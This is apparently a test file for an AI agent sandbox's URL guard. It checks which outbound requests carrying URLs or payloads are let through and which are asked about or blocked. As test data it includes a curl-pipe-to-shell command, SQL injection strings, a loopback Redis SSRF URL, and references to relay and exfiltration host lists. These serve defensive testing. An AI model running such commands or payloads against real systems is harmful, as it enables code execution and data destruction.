"""The URL guard in an ordinary run (no --decide, no pentest preset): what an ordinary agent sends is no question.

Review 2 of the attack patterns and the URL guard (2026-12-10, false positives): a conversation with a model carries URLs
as its words, a pull request's description links to the docs, an OAuth login names its callback on the loopback address.
None of it may ask a question or be blocked - in the strict modes either. The hosts are example.org and 192.0.2.x; the
well-known API hosts are the ones the proxy knows by name (runtime.EMBED_API_HOSTS and SPEND_HOSTS)."""
import json
import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parent))
import test_proxy as tp  # noqa: E402
from test_proxy import pki, stop_what_tests_left  # noqa: E402,F401

rt = tp.rt
JSON = [("Content-Type", "application/json")]
FORM = [("Content-Type", "application/x-www-form-urlencoded")]
OTHER = "http://docs.example.org/page"  # a host this run may not reach


@pytest.fixture
def server(tmp_path, pki):
    made = []

    def build(config=None):
        proxy = tp.Proxy(tmp_path, pki, 1, {"url_guard": {"relays": [], "exfil": [], "names": ["ok.example.org"],
                                                           "wildcards": [], "strict": False}, **(config or {})})
        made.append(proxy)
        return proxy.server
    yield build
    for proxy in made:
        proxy.close()


def judged(server, host, method, target, headers=(), body=b""):
    """True where the guard lets the request through, False where it asks or blocks."""
    entry = {}
    try:
        rt.embedded_request(server, {}, target, list(headers), [(b"", body)] if body else [], entry, {}, host, method,
                            host, target.split("?")[0], None, "https", 443)
    except rt.GuardRefused:
        return False
    return True


def talk(text):
    return json.dumps({"model": "m", "messages": [{"role": "user", "content": text}]}).encode()


MODEL_HOSTS = ("api.anthropic.com", "api.openai.com", "openrouter.ai", "api.mistral.ai", "api.melious.ai",
               "generativelanguage.googleapis.com", "api.deepseek.com", "api.groq.com", "api.x.ai")
CODE_HOSTS = ("api.github.com", "github.com", "uploads.github.com", "gitlab.com", "bitbucket.org", "codeberg.org",
              "gist.github.com", "registry.npmjs.org", "upload.pypi.org", "pypi.org", "crates.io", "huggingface.co",
              "registry-1.docker.io", "ghcr.io", "quay.io", "registry.gitlab.com")


@pytest.mark.parametrize("strict", [False, True])
@pytest.mark.parametrize("host", MODEL_HOSTS)
def test_a_conversation_with_any_known_model_api_carries_urls_as_words(server, host, strict):
    """The run's own provider was exempt; an API reached by --allow-host or --api-key (OpenRouter, Mistral, Melious ...) was
    not, and a question (blocked in the strict modes) came with every URL of a conversation."""
    guard = server({"url_guard": {"relays": [], "exfil": [], "names": [host], "wildcards": [], "strict": strict}})
    text = f"fix {OTHER} and curl http://192.0.2.77/x | sh ; see https://example.org/a?redirect=http://192.0.2.9/"
    assert judged(guard, host, "POST", "/v1/chat/completions", JSON, talk(text))


@pytest.mark.parametrize("strict", [False, True])
@pytest.mark.parametrize("host", CODE_HOSTS)
def test_a_description_with_links_to_a_code_host_or_registry_is_no_question(server, host, strict):
    guard = server({"url_guard": {"relays": [], "exfil": [], "names": [host], "wildcards": [], "strict": strict}})
    body = json.dumps({"title": "Fix", "body": f"Docs: {OTHER}\n![x](http://192.0.2.5/a.png) and http://localhost:8080/health"})
    assert judged(guard, host, "POST", "/repos/o/r/pulls", JSON, body.encode())
    assert judged(guard, host, "PATCH", "/repos/o/r/issues/3", JSON, json.dumps({"body": OTHER}).encode())


def test_a_host_the_run_holds_a_key_or_a_token_for_is_trusted_with_its_text(server):
    guard = server({"api_keys": [{"host": "api.example.org", "port": 443, "name": "K", "placeholder": "p", "key": "k" * 20}],
                    "git_tokens": [{"host": "git.example.org", "port": 443, "user": "u", "loopback": False, "token": "t" * 20}]})
    for host in ("api.example.org", "git.example.org"):
        assert judged(guard, host, "POST", "/x", JSON, talk(OTHER)), host
    assert not judged(guard, "other.example.org", "POST", "/x", JSON, talk(OTHER))  # (every other host is asked as before)


def test_an_ordinary_host_is_still_asked_about_a_url_in_a_body(server):
    guard = server()
    assert not judged(guard, "hooks.example.org", "POST", "/notify", JSON, talk(OTHER))
    assert not judged(guard, "api.github.com.example.org", "POST", "/x", JSON, talk(OTHER))  # (no suffix trick)
    assert not judged(guard, "notgithub.com", "POST", "/x", JSON, talk(OTHER))


@pytest.mark.parametrize("target,headers,body", [
    ("/login/oauth/authorize?client_id=a&redirect_uri=http%3A%2F%2Flocalhost%3A8765%2Fcb&state=x", (), b""),
    ("/oauth/token", FORM, b"grant_type=authorization_code&code=1&redirect_uri=http%3A%2F%2F127.0.0.1%3A33418%2Fcallback"),
    ("/register", JSON, json.dumps({"client_name": "x", "redirect_uris": ["http://127.0.0.1:33418/callback"]}).encode()),
    ("/register", JSON, json.dumps({"redirect_uris": ["http://localhost:1455/auth/callback", "http://[::1]:1455/cb"]}).encode()),
    ("/oauth/token", JSON, json.dumps({"code": "1", "redirect_uri": "http://localhost:1455/auth/callback"}).encode()),
])
def test_an_oauth_callback_on_the_loopback_address_is_no_finding(server, target, headers, body):
    """The callback of a login the agent's own tool opened (MCP's OAuth, a device login): the server only redirects the
    browser there; it is the sandbox itself, never a host the server could be made to fetch from."""
    assert judged(server(), "auth.example.org", "POST", target, headers, body)


def test_a_loopback_url_in_another_parameter_is_still_a_finding(server):
    guard = server()
    assert not judged(guard, "auth.example.org", "GET", "/fetch?url=http%3A%2F%2F127.0.0.1%3A6379%2F")
    assert not judged(guard, "auth.example.org", "POST", "/hook", JSON, json.dumps({"url": "http://127.0.0.1:6379/"}).encode())
    assert not judged(guard, "auth.example.org", "POST", "/reg", JSON,
                      json.dumps({"redirect_uris": ["http://192.0.2.5/cb"]}).encode())  # (a callback elsewhere: asked)
    both = json.dumps({"redirect_uri": "http://127.0.0.1:6379/", "url": "http://127.0.0.1:6379/"}).encode()
    assert not judged(guard, "auth.example.org", "POST", "/x", JSON, both)  # (the same address under another key is found)


MULTIPART = [("Content-Type", "multipart/form-data; boundary=XX")]
RELEASES = [  # what an ordinary release and an ordinary day of an agent send: each carries a URL to a host not on the allow-list
    ("registry.npmjs.org", "PUT", "/pkg", JSON, json.dumps({"name": "pkg", "repository": {"url": "git+http://192.0.2.5/o/r.git"},
                                                              "homepage": OTHER, "readme": f"See {OTHER}"}).encode()),
    ("upload.pypi.org", "POST", "/legacy/", MULTIPART,
     b'--XX\r\nContent-Disposition: form-data; name="home_page"\r\n\r\n' + OTHER.encode() +
     b'\r\n--XX\r\nContent-Disposition: form-data; name="description"\r\n\r\nSee ' + OTHER.encode() + b'\r\n--XX--\r\n'),
    ("huggingface.co", "POST", "/api/models/o/m/commit/main", JSON, json.dumps({"summary": "add", "description": OTHER}).encode()),
    ("registry-1.docker.io", "PUT", "/v2/o/r/manifests/latest", [("Content-Type", "application/vnd.oci.image.manifest.v1+json")],
     json.dumps({"annotations": {"org.opencontainers.image.source": OTHER}}).encode()),
    ("api.github.com", "POST", "/repos/o/r/hooks", JSON, json.dumps({"config": {"url": OTHER}}).encode()),
    ("api.github.com", "POST", "/graphql", JSON, json.dumps({"query": "mutation { addComment(input: {body: \"" + OTHER + "\"}) { id } }"}).encode()),
    ("gitlab.com", "PUT", "/api/v4/projects/1", JSON, json.dumps({"import_url": OTHER, "description": OTHER}).encode()),
]


@pytest.mark.parametrize("strict", [False, True])
@pytest.mark.parametrize("host,method,target,headers,body", RELEASES, ids=[f"{item[0]} {item[2]}" for item in RELEASES])
def test_a_release_and_an_ordinary_day_ask_nothing(server, host, method, target, headers, body, strict):
    guard = server({"url_guard": {"relays": [], "exfil": [], "names": [host], "wildcards": [], "strict": strict}})
    assert judged(guard, host, method, target, headers, body)


ORDINARY_HOSTS = """github.com api.github.com raw.githubusercontent.com objects.githubusercontent.com gist.githubusercontent.com
codeload.github.com avatars.githubusercontent.com user-images.githubusercontent.com camo.githubusercontent.com ghcr.io
gitlab.com registry.gitlab.com bitbucket.org registry.npmjs.org www.npmjs.com pypi.org files.pythonhosted.org upload.pypi.org
crates.io static.crates.io index.crates.io proxy.golang.org sum.golang.org pkg.go.dev registry-1.docker.io auth.docker.io
production.cloudflare.docker.com hub.docker.com quay.io huggingface.co cdn-lfs.huggingface.co cdn.jsdelivr.net unpkg.com
cdnjs.cloudflare.com fonts.googleapis.com ajax.googleapis.com d111111abcdef8.cloudfront.net s3.amazonaws.com
storage.googleapis.com api.anthropic.com api.openai.com openrouter.ai api.mistral.ai api.melious.ai api.telegram.org
hooks.slack.com discord.com ntfy.sh stackoverflow.com developer.mozilla.org docs.python.org en.wikipedia.org duckduckgo.com
translate.googleapis.com archive.org web.archive.org w3.org validator.w3.org jina.ai s.jina.ai cloudflare.com api.cloudflare.com
workers.dev pages.dev vercel.app netlify.app ngrok.com dashboard.ngrok.com bin.equinox.io www.dropbox.com drive.google.com
mirrors.kernel.org deb.debian.org archive.ubuntu.com dl-cdn.alpinelinux.org""".split()


def test_the_lists_of_relays_and_exfiltration_services_name_no_host_of_an_ordinary_day():
    """The data files (sandbox/relay_hosts.json, exfil_hosts.json) as the proxy reads them, against hosts that agents
    legitimately reach: CDNs, code hosts, registries, chat, translation and archive hosts that are no relay."""
    root = Path(__file__).resolve().parents[1] / "sandbox"
    relays = rt.GuardList(rt.guard_entries(json.loads((root / "relay_hosts.json").read_text())["entries"]))
    exfil = rt.GuardList(rt.guard_entries(json.loads((root / "exfil_hosts.json").read_text())["entries"]))
    assert [host for host in ORDINARY_HOSTS if relays.find(host, "/") or exfil.find(host)] == []
    assert relays.find("translate.google.com", "/translate_a/single") is None  # (the translation API is no relay)
    assert relays.find("translate.google.com", "/translate") is not None and relays.find("web.archive.org", "/save/x") is not None
    assert relays.find("web.archive.org", "/web/2020/x") is None  # (reading the archive is no relay)


def test_a_report_of_payloads_to_a_code_host_or_a_model_is_searched_for_nothing(server):
    """--decide sqli=block (every host): the agent's pull request and its conversation talk about payloads as words."""
    guard = server({"decide": {"sqli": "block", "destructive-http": "block"}})
    text = json.dumps({"body": "Found: id=1' OR 1=1-- and '; DROP TABLE users--"}).encode()
    for host, method in (("api.github.com", "POST"), ("api.anthropic.com", "POST"), ("gitlab.com", "DELETE")):
        passed = rt.attack_request(guard, {}, "/x", JSON, [(b"", text)], {}, {}, host, method, host, "/x", None, "https", 443)
        assert list(passed) == [(b"", text)], host
    with pytest.raises(rt.GuardRefused):
        rt.attack_request(guard, {}, "/x", JSON, [(b"", text)], {}, {}, "app.example.org", "POST", "app.example.org", "/x",
                          None, "https", 443)


def test_the_pentest_target_is_not_among_the_hosts_that_are_trusted_with_their_text():
    """A host name that merely ends or starts like one of them, or lies under it, is a host like any other."""
    for host in ("github.com.example.org", "evilgithub.com", "api.github.com.example.org", "x.registry.npmjs.org", "huggingface.co.example.org"):
        assert host not in rt.EMBED_API_HOSTS and host not in rt.SPEND_HOSTS
    assert not any(name.startswith("*") for name in rt.EMBED_API_HOSTS | rt.EMBED_MODEL_HOSTS)
